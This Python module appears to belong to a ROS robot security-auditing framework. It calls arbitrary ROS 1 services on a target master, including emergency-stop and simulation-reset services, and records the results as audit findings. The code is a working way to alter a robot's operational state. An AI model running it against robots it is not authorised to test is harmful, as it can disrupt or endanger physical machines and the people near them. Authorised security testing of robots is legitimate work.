"""
ROS 1 service manipulation module.
Calls robot services to alter its operational state.
"""
from __future__ import annotations

import os
import re
import importlib

_ROS_NAME_RE = re.compile(r"^[A-Za-z0-9_/~-]+$")
_ROS_TYPE_RE = re.compile(r"^[A-Za-z0-9_]+/[A-Za-z0-9_]+$")

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
)

HIGH_IMPACT_SERVICES = {
    "/robot/e_stop",
    "/move_base/clear_costmaps",
    "/gazebo/reset_simulation",
    "/gazebo/set_model_state",
}


class ROS1ServiceCallModule(AttackModule):
    MODULE_NAME = "ros1_service_call"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 5
    DESCRIPTION = "Calls ROS 1 services to alter the robot's operational state."
    REQUIRED_PARAMS = ["service_name", "service_type"]
    OPTIONAL_PARAMS = ["service_args"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")
        if not params.service_name or not _ROS_NAME_RE.match(params.service_name):
            raise ValueError(f"invalid service_name: {params.service_name!r}")
        if not params.service_type or not _ROS_TYPE_RE.match(params.service_type):
            raise ValueError(f"invalid service_type (expected pkg/Type): {params.service_type!r}")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        import genpy.message

        os.environ["ROS_MASTER_URI"] = params.master_uri

        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        self.log.info(f"Calling ROS 1 service: {params.service_name} (type: {params.service_type})")

        # Resolve the service class
        pkg, name = params.service_type.split("/")
        svc_mod = importlib.import_module(f"{pkg}.srv")
        svc_class = getattr(svc_mod, name)
        request_class = getattr(svc_mod, f"{name}Request")

        rospy.init_node("rosario_service_caller", anonymous=True)

        response_str = ""
        success = False
        try:
            rospy.wait_for_service(params.service_name, timeout=10)
            proxy = rospy.ServiceProxy(params.service_name, svc_class)
            request = request_class()
            if params.service_args:
                genpy.message.fill_message_args(request, [params.service_args])
            response = proxy(request)
            response_str = str(response)
            success = True
            self.log.success(f"Service responded: {response_str}")
        except Exception as e:
            response_str = str(e)
            self.log.warning(f"Error calling service: {e}")
        finally:
            rospy.signal_shutdown("done")

        severity = Severity.CRITICAL if params.service_name in HIGH_IMPACT_SERVICES else Severity.HIGH

        findings = [
            Finding(
                title=f"Service called: {params.service_name}",
                description=f"{'Invocation succeeded' if success else 'Invocation failed'} for {params.service_name}.",
                evidence=f"Response: {response_str}",
                severity=severity if success else Severity.MEDIUM,
            )
        ]

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity if success else Severity.MEDIUM,
            summary=f"Service {params.service_name}: {'succeeded' if success else 'failed'}",
            findings=findings,
            raw_output=response_str,
            success=success,
            error_message=None if success else response_str,
        )
